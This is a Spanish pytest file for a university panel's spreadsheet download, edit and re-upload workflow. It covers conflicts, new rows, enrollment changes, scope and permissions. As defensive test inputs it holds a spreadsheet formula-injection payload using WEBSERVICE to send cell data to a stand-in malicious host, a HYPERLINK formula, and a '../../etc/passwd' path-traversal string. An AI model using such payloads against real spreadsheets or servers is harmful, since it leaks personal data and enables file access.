"""Planilla de seguimiento (etapa 7): descargar, editar con openpyxl y volver a subir.

Lo que pide el plan:
- descargar, editar 3 filas y subir → 3 cambios;
- editar una persona en el panel y subir una planilla vieja → 1 conflicto y ningún
  cambio sobre ella;
- un archivo con fórmulas no ejecuta nada.
"""

from io import BytesIO

import pytest
from openpyxl import load_workbook

from app.aplicacion.panel.puertos import FiltroSeguimiento
from app.dominio.errores import NoEncontrado, PermisoDenegado, ReglaIncumplida
from app.dominio.interesados import DatosPersona, DatosSeguimiento
from tests.test_panel_interesados import CLAVE, actor


@pytest.fixture
def panel():
    from tests.dobles_panel import crear_panel
    p = crear_panel()
    b = p.base
    p.coord_id = b.agregar_usuario("Coord", "coord@ucb.edu.bo", "coordinador", contrasena=CLAVE)
    p.ana_id = b.agregar_usuario("Ana", "ana@ucb.edu.bo", "responsable_academico", contrasena=CLAVE)
    b.agregar_usuario("Admin", "admin@ucb.edu.bo", "administrador", contrasena=CLAVE)
    b.estado.departamentos[1]["coordinador"] = p.coord_id
    b.estado.carreras[1]["responsable"] = p.ana_id
    p.v5 = p.agregar_convocatoria(10, 5, estado="inscripciones_abiertas")
    p.calidad = p.agregar_convocatoria(20, 4, estado="inscripciones_abiertas")
    p.luis = p.agregar_persona("Luis", "+59170000091", p.v5, perfil_id=2)
    p.eva = p.agregar_persona("Eva", "+59170000092", p.v5)
    p.juan = p.agregar_persona("Juan", "+59170000093", p.v5)
    p.marta = p.agregar_persona("Marta", "+59170000094", p.calidad)
    p.rosa = p.agregar_persona("Rosa", "+59170000095", programa_futuro_id=11)
    p.coord, p.ana, p.admin = (actor(p, c) for c in ("coord@ucb.edu.bo", "ana@ucb.edu.bo", "admin@ucb.edu.bo"))
    return p


class Libro:
    """La planilla descargada, abierta con openpyxl como si la editara una persona."""

    def __init__(self, contenido: bytes):
        self.libro = load_workbook(BytesIO(contenido))

    def hoja(self, prefijo: str):
        return next(self.libro[n] for n in self.libro.sheetnames if n.startswith(prefijo))

    def columna(self, hoja, titulo: str) -> int:
        return next(c.column for c in hoja[1] if c.value == titulo)

    def fila_de(self, hoja, nombre: str) -> int:
        col = self.columna(hoja, "Nombres")
        return next(r for r in range(2, hoja.max_row + 1) if hoja.cell(r, col).value == nombre)

    def poner(self, prefijo: str, nombre: str, titulo: str, valor) -> None:
        hoja = self.hoja(prefijo)
        hoja.cell(self.fila_de(hoja, nombre), self.columna(hoja, titulo)).value = valor

    def agregar(self, prefijo: str, valores: dict) -> None:
        hoja = self.hoja(prefijo)
        nombres = self.columna(hoja, "Nombres")
        fila = next(r for r in range(2, hoja.max_row + 2) if hoja.cell(r, nombres).value is None)
        for titulo, valor in valores.items():
            hoja.cell(fila, self.columna(hoja, titulo)).value = valor

    def bytes(self) -> bytes:
        salida = BytesIO()
        self.libro.save(salida)
        return salida.getvalue()


def descargar(panel, quien=None) -> Libro:
    return Libro(panel.planillas.descargar(quien or panel.coord, FiltroSeguimiento()))


def estados(previa, con_sin_cambios: bool = False) -> dict[str, list[str]]:
    """Personas por resultado. Las filas sin cambios se omiten, como en la vista previa."""
    resultado: dict[str, list[str]] = {}
    for f in previa.filas:
        if con_sin_cambios or f.estado != "sin_cambios":
            resultado.setdefault(f.estado, []).append(f.persona)
    return resultado


# --- Descargar ---------------------------------------------------------------------------------------


def test_una_hoja_por_convocatoria_con_columnas_protegidas_y_ocultas(panel):
    libro = descargar(panel).libro
    assert libro.sheetnames[0] == "Instrucciones" and libro["_hojas"].sheet_state == "veryHidden"
    hojas = [n for n in libro.sheetnames if n not in ("Instrucciones", "_hojas")]
    assert sorted(hojas) == ["Futura Redes", "V4 Calidad", "V5 Ciberseguridad"]
    v5 = libro["V5 Ciberseguridad"]
    titulos = [c.value for c in v5[1]]
    oculta = {t: v5.column_dimensions[v5.cell(1, i + 1).column_letter].hidden for i, t in enumerate(titulos)}
    assert oculta["id"] and oculta["revisión"] and not oculta["Notas"]
    assert v5.protection.sheet
    notas = titulos.index("Notas") + 1
    assert not v5.cell(2, notas).protection.locked  # editable
    assert v5.cell(2, titulos.index("Nombres") + 1).protection.locked  # el nombre se cambia en la ficha
    assert "datos personales" in libro["Instrucciones"]["A2"].value


def test_la_responsable_descarga_solo_su_alcance(panel):
    hojas = descargar(panel, panel.ana).libro.sheetnames
    assert "V4 Calidad" not in hojas and "V5 Ciberseguridad" in hojas


def test_un_valor_que_parece_formula_se_descarga_como_texto(panel):
    [fila] = panel.filas(panel.luis)
    panel.interesados.editar_seguimiento(panel.coord, panel.luis, fila.interes_id, 1,
                                         DatosSeguimiento("nuevo", "=HYPERLINK(\"http://malo\")"))
    libro = descargar(panel)
    hoja = libro.hoja("V5")
    celda = hoja.cell(libro.fila_de(hoja, "Luis"), libro.columna(hoja, "Notas"))
    assert celda.data_type == "s" and celda.quotePrefix


# --- Subir: lo que pide el plan ----------------------------------------------------------------------------


def test_editar_tres_filas_da_tres_cambios(panel):
    libro = descargar(panel)
    libro.poner("V5", "Luis", "Apellidos", "Mamani")
    libro.poner("V5", "Eva", "Estado del interés", "Contactado")
    libro.poner("V5", "Juan", "Notas", "Pidió el brochure")
    previa = panel.planillas.vista_previa(panel.coord, libro.bytes())
    assert estados(previa) == {"cambiara": ["Luis", "Eva", "Juan"]}
    assert panel.base.estado.personas[panel.luis]["datos"].apellidos is None  # todavía nada
    hecho = panel.planillas.confirmar(panel.coord, previa.ruta)
    assert hecho.aplicables == 3
    e = panel.base.estado
    assert e.personas[panel.luis]["datos"].apellidos == "Mamani"
    assert [f.estado_interes for f in panel.filas(panel.eva)] == ["contactado"]
    assert [f.notas for f in panel.filas(panel.juan)] == ["Pidió el brochure"]
    assert panel.almacen.guardados == {}  # la planilla subida (datos personales) se borra al aplicarla


def test_subir_dos_veces_el_mismo_archivo_no_cambia_nada_la_segunda(panel):
    libro = descargar(panel)
    libro.poner("V5", "Eva", "Estado del interés", "Contactado")
    libro.agregar("V5", {"Nombres": "Carla", "Celular": "70000096"})
    contenido = libro.bytes()
    panel.planillas.confirmar(panel.coord, panel.planillas.vista_previa(panel.coord, contenido).ruta)
    antes = repr(panel.base.estado)
    segunda = panel.planillas.vista_previa(panel.coord, contenido)
    assert "cambiara" not in estados(segunda) and "nueva" not in estados(segunda)
    panel.planillas.confirmar(panel.coord, segunda.ruta)
    assert repr(panel.base.estado) == antes


def test_una_planilla_vieja_da_conflicto_y_no_pisa_lo_editado_en_el_panel(panel):
    libro = descargar(panel)  # descarga antes del cambio
    panel.interesados.editar_persona(panel.coord, panel.luis, 1, DatosPersona("Luis", "70000091", "Quispe"))
    libro.poner("V5", "Luis", "Apellidos", "Mamani")
    libro.poner("V5", "Eva", "Correo", "eva@ejemplo.com")
    previa = panel.planillas.vista_previa(panel.coord, libro.bytes())
    assert estados(previa) == {"conflicto": ["Luis Quispe"], "cambiara": ["Eva"]}
    assert "después de tu descarga" in next(f for f in previa.filas if f.persona == "Luis Quispe").detalle[0]
    panel.planillas.confirmar(panel.coord, previa.ruta)
    assert panel.base.estado.personas[panel.luis]["datos"].apellidos == "Quispe"
    assert panel.base.estado.personas[panel.eva]["datos"].correo == "eva@ejemplo.com"


def test_una_formula_no_se_ejecuta_y_la_fila_es_un_error(panel):
    libro = descargar(panel)
    libro.poner("V5", "Luis", "Notas", '=WEBSERVICE("http://malo.ejemplo/?d="&B2)')
    libro.poner("V5", "Eva", "Correo", "=1+1")
    previa = panel.planillas.vista_previa(panel.coord, libro.bytes())
    assert estados(previa) == {"error": ["Luis", "Eva"]}
    assert all("fórmula" in f.detalle[0] for f in previa.filas if f.estado == "error")
    antes = repr(panel.base.estado)
    panel.planillas.confirmar(panel.coord, previa.ruta)
    assert repr(panel.base.estado) == antes


# --- Subir: más casos ----------------------------------------------------------------------------------


def test_una_fila_nueva_registra_a_la_persona_con_origen_planilla(panel):
    libro = descargar(panel)
    libro.agregar("V5", {"Nombres": "Carla", "Apellidos": "Rojas", "Celular": "70000096",
                         "Inscripción confirmada (sí/no)": "sí", "Perfil": "Alumni UCB"})
    previa = panel.planillas.vista_previa(panel.coord, libro.bytes())
    assert estados(previa) == {"nueva": ["Carla Rojas"]}
    panel.planillas.confirmar(panel.coord, previa.ruta)
    [carla] = [i for i, p in panel.base.estado.personas.items() if p["datos"].nombres == "Carla"]
    assert panel.base.estado.personas[carla]["canal"] == "planilla"
    assert panel.base.estado.consentimientos[(carla, "seguimiento")]["origen"] == "planilla"
    [fila] = panel.filas(carla)
    assert fila.estado_inscripcion == "confirmada" and fila.perfil == "Alumni UCB"


def test_una_fila_nueva_con_el_celular_de_alguien_le_agrega_el_interes(panel):
    libro = descargar(panel)
    libro.agregar("V5", {"Nombres": "Marta", "Celular": "+59170000094"})  # Marta: interesada en Calidad
    previa = panel.planillas.vista_previa(panel.coord, libro.bytes())
    assert estados(previa) == {"nueva": ["Marta"]}
    panel.planillas.confirmar(panel.coord, previa.ruta)
    assert {f.convocatoria_id for f in panel.filas(panel.marta)} == {panel.v5, panel.calidad}
    assert len(panel.base.estado.personas) == 5


def test_una_fila_nueva_con_el_celular_de_otra_persona_es_conflicto(panel):
    libro = descargar(panel)
    libro.agregar("V5", {"Nombres": "Pedro", "Celular": "70000091"})  # es el celular de Luis
    assert estados(panel.planillas.vista_previa(panel.coord, libro.bytes())) == {"conflicto": ["Luis"]}


def test_inscribir_y_retirar_desde_la_planilla(panel):
    panel.inscribir(panel.eva, panel.v5)
    libro = descargar(panel)
    libro.poner("V5", "Luis", "Inscripción confirmada (sí/no)", "sí")  # perfil: el que declaró en el chat
    libro.poner("V5", "Eva", "Inscripción confirmada (sí/no)", "no")
    libro.poner("V5", "Juan", "Inscripción confirmada (sí/no)", "sí")  # sin perfil: error
    previa = panel.planillas.vista_previa(panel.coord, libro.bytes())
    assert estados(previa) == {"cambiara": ["Luis", "Eva"], "error": ["Juan"]}
    panel.planillas.confirmar(panel.coord, previa.ruta)
    assert [f.estado_inscripcion for f in panel.filas(panel.luis)] == ["confirmada"]
    assert [f.estado_inscripcion for f in panel.filas(panel.eva)] == ["retirada"]


def test_datos_invalidos_y_cambios_que_no_corresponden_son_errores(panel):
    libro = descargar(panel)
    libro.poner("V5", "Luis", "Correo", "luis@")
    libro.poner("V5", "Eva", "Estado del interés", "Inscrita")
    libro.poner("V5", "Juan", "Celular", "70000099")  # el celular se cambia en la ficha
    libro.poner("Futura", "Rosa", "Inscripción confirmada (sí/no)", "sí")
    previa = panel.planillas.vista_previa(panel.coord, libro.bytes())
    assert estados(previa) == {"error": ["Luis", "Eva", "Juan", "Rosa"]}


def test_una_hoja_fuera_del_alcance_no_se_aplica(panel):
    libro = descargar(panel)  # el coordinador descarga todo
    libro.poner("V4", "Marta", "Notas", "Llamar")
    libro.poner("V5", "Luis", "Notas", "Llamar")
    previa = panel.planillas.vista_previa(panel.ana, libro.bytes())  # la sube Ana
    assert estados(previa) == {"error": ["Marta"], "cambiara": ["Luis"]}


def test_un_archivo_que_no_es_la_planilla_se_rechaza(panel):
    with pytest.raises(ReglaIncumplida, match="no es una planilla de Excel"):
        panel.planillas.vista_previa(panel.coord, b"%PDF-1.7 no soy un excel")
    from openpyxl import Workbook
    otro = BytesIO()
    Workbook().save(otro)
    with pytest.raises(ReglaIncumplida, match="no es la descargada del panel"):
        panel.planillas.vista_previa(panel.coord, otro.getvalue())


def test_solo_se_confirma_la_planilla_propia(panel):
    libro = descargar(panel)
    libro.poner("V5", "Luis", "Notas", "Llamar")
    previa = panel.planillas.vista_previa(panel.ana, libro.bytes())
    with pytest.raises(NoEncontrado):
        panel.planillas.confirmar(panel.coord, previa.ruta)
    with pytest.raises(NoEncontrado):
        panel.planillas.confirmar(panel.ana, "../../etc/passwd")
    panel.planillas.descartar(panel.ana, previa.ruta)
    with pytest.raises(NoEncontrado, match="ya se aplicó o se descartó"):
        panel.planillas.confirmar(panel.ana, previa.ruta)


def test_el_administrador_no_usa_planillas(panel):
    with pytest.raises(PermisoDenegado):
        panel.planillas.descargar(panel.admin, FiltroSeguimiento())
